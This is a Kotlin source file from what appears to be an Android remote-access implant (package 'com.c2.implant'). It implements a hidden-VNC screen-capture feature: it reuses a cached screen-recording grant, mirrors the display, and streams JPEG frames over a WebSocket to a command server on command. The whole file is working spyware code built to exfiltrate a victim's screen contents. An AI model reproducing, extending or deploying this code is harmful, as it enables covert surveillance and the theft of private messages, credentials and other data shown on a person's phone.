package com.c2.implant.features.hvnc

import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.media.Image
import android.media.ImageReader
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import android.util.Log
import com.c2.implant.ImplantService
import com.c2.implant.core.J
import com.c2.implant.net.WsClient
import java.io.ByteArrayOutputStream
import java.util.concurrent.atomic.AtomicBoolean

/**
 * Static projection token store. Separate from HVncManager so that
 * ScreenCaptureProxyActivity can store a grant without touching the
 * manager's lifecycle.
 */
object ProjectionCache {
    @Volatile private var resultCode: Int = 0
    @Volatile private var resultData: Intent? = null

    fun set(code: Int, data: Intent) {
        resultCode = code
        resultData = data
    }

    fun clear() {
        resultCode = 0
        resultData = null
    }

    fun hasPermission(): Boolean = resultCode != 0 && resultData != null

    fun consume(): Pair<Int, Intent>? {
        val c = resultCode
        val d = resultData
        return if (c != 0 && d != null) Pair(c, d) else null
    }

    fun peekResultCode(): Int = resultCode
}

class HVncManager private constructor(private val ctx: Context) {

    @Volatile private var projection: MediaProjection? = null
    @Volatile private var virtualDisplay: VirtualDisplay? = null
    @Volatile private var reader: ImageReader? = null
    @Volatile private var thread: HandlerThread? = null
    @Volatile private var callbackThread: HandlerThread? = null
    @Volatile private var handler: Handler? = null
    @Volatile private var seq = 0L
    @Volatile private var minIntervalMs = 333L
    @Volatile private var lastFrame = 0L
    @Volatile private var width = 720
    @Volatile private var height = 1280
    @Volatile private var density = 320
    @Volatile private var fgsActive = false

    private val running = AtomicBoolean(false)

    fun isStreaming(): Boolean = running.get()

    fun startStream(fps: Int, cmdId: String?): Boolean {
        val token = ProjectionCache.consume()
        if (token == null) {
            sendStatus("no_projection", cmdId)
            return false
        }
        if (!running.compareAndSet(false, true)) return true
        try {
            minIntervalMs = (1000L / maxOf(1, fps)).coerceAtLeast(33L)
            width = ctx.resources.displayMetrics.widthPixels
            height = ctx.resources.displayMetrics.heightPixels
            density = ctx.resources.displayMetrics.densityDpi

            // Step 1: obtain MediaProjection BEFORE upgrading FGS.
            // Guard: getMediaProjection throws on Android 14 if the token is reused.
            val mpm = ctx.getSystemService(Context.MEDIA_PROJECTION_SERVICE)
                as MediaProjectionManager
            val mp = try {
                mpm.getMediaProjection(token.first, token.second)
            } catch (e: Throwable) {
                Log.e(TAG, "getMediaProjection threw (token reused?)", e)
                running.set(false)
                sendStatus("projection_token_invalid", cmdId)
                return false
            }
            if (mp == null) {
                running.set(false)
                sendStatus("projection_failed", cmdId)
                return false
            }
            projection = mp

            // ANDROID 14 REQUIREMENT: Must register a callback before starting capture.
            callbackThread = HandlerThread("HVncMpCb").apply { start() }
            val cbHandler = Handler(callbackThread!!.looper)
            mp.registerCallback(object : MediaProjection.Callback() {
                override fun onStop() {
                    Log.w(TAG, "Projection stopped by system (callback)")
                    running.set(false)
                }
            }, cbHandler)

            // Step 2: upgrade FGS — projection exists, VirtualDisplay not yet created.
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                try {
                    ImplantService.instance?.upgradeFgsType(
                        ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
                    fgsActive = true
                } catch (e: Throwable) {
                    Log.e(TAG, "FGS upgrade failed", e)
                }
            }

            // Step 3: create VirtualDisplay. FGS is active, callback registered.
            val t = HandlerThread("implant-screen").also { it.start() }
            thread = t
            val h = Handler(t.looper); handler = h

            val ir = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
            reader = ir
            ir.setOnImageAvailableListener({ r ->
                val img = try { r.acquireLatestImage() } catch (_: Throwable) { null }
                if (img != null) {
                    try {
                        val now = System.currentTimeMillis()
                        if (now - lastFrame >= minIntervalMs) {
                            lastFrame = now
                            val jpeg = imageToJpeg(img, width, height, 60)
                            if (jpeg != null) {
                                val payload = J.obj()
                                    .put("seq", seq++)
                                    .put("ts", now)
                                    .put("size", jpeg.size)
                                    .put("data", Base64.encodeToString(jpeg, Base64.NO_WRAP))
                                    .build()
                                try { WsClient.get()?.send("screen_frame", payload) }
                                catch (_: Throwable) {}
                            }
                        }
                    } finally {
                        try { img.close() } catch (_: Throwable) {}
                    }
                }
            }, h)

            try {
                virtualDisplay = mp.createVirtualDisplay(
                    "implant-screen", width, height, density,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    ir.surface, null, h)
            } catch (e: Throwable) {
                Log.e(TAG, "createVirtualDisplay failed", e)
                releaseInternal(); sendStatus("virtual_display_failed", cmdId)
                return false
            }
            if (virtualDisplay == null) {
                releaseInternal(); sendStatus("virtual_display_null", cmdId)
                return false
            }
            sendStatus("streaming", cmdId)
            return true
        } catch (e: Throwable) {
            Log.e(TAG, "startStream failed", e)
            releaseInternal()
            sendStatus("error:${e.message}", cmdId)
            return false
        }
    }

    fun stopStream(cmdId: String?): Boolean {
        if (!running.compareAndSet(true, false)) return false
        releaseInternal()
        sendStatus("stopped", cmdId)
        return true
    }

    private fun releaseInternal() {
        // Order: VirtualDisplay first, then downgrade FGS. projection.stop()
        // is NEVER called — Android 14 SecurityException for cross-context stop.
        try { virtualDisplay?.release() } catch (_: Throwable) {}
        virtualDisplay = null
        try { reader?.close() } catch (_: Throwable) {}
        reader = null
        try { thread?.quitSafely() } catch (_: Throwable) {}
        thread = null
        handler = null
        
        try { callbackThread?.quitSafely() } catch (_: Throwable) {}
        callbackThread = null

        projection = null

        if (fgsActive) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                try {
                    ImplantService.instance?.releaseType(
                        ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
                } catch (_: Throwable) {}
            }
            fgsActive = false
        }
    }

    private fun imageToJpeg(img: Image, w: Int, h: Int, quality: Int): ByteArray? {
        return try {
            val plane = img.planes[0]
            val rowStride = plane.rowStride
            val pixelStride = plane.pixelStride
            val rowPadding = rowStride - pixelStride * w
            val bmp = Bitmap.createBitmap(
                w + rowPadding / pixelStride, h, Bitmap.Config.ARGB_8888)
            bmp.copyPixelsFromBuffer(plane.buffer)
            val cropped = Bitmap.createBitmap(bmp, 0, 0, w, h)
            val baos = ByteArrayOutputStream()
            cropped.compress(Bitmap.CompressFormat.JPEG, quality, baos)
            try { bmp.recycle() } catch (_: Throwable) {}
            if (cropped !== bmp) try { cropped.recycle() } catch (_: Throwable) {}
            baos.toByteArray()
        } catch (_: Throwable) { null }
    }

    private fun sendStatus(status: String, cmdId: String?) {
        try {
            val o = J.obj()
                .put("type", "status")
                .put("status", status)
                .put("streaming", running.get())
                .put("width", width)
                .put("height", height)
                .put("ts", System.currentTimeMillis())
            if (cmdId != null) o.put("cmd_id", cmdId)
            WsClient.get()?.send("screen_stream_status", o.build())
        } catch (_: Throwable) {}
    }

    fun shutdown() {
        running.set(false)
        releaseInternal()
    }

    companion object {
        private const val TAG = "ImplantHVnc"
        @Volatile private var inst: HVncManager? = null

        @Synchronized
        fun getInstance(ctx: Context): HVncManager {
            val i = inst ?: HVncManager(ctx.applicationContext).also { inst = it }
            return i
        }

        @Synchronized
        fun getInstance(): HVncManager {
            return inst ?: throw IllegalStateException(
                "HVncManager not initialized; call getInstance(ctx) first")
        }
    }
}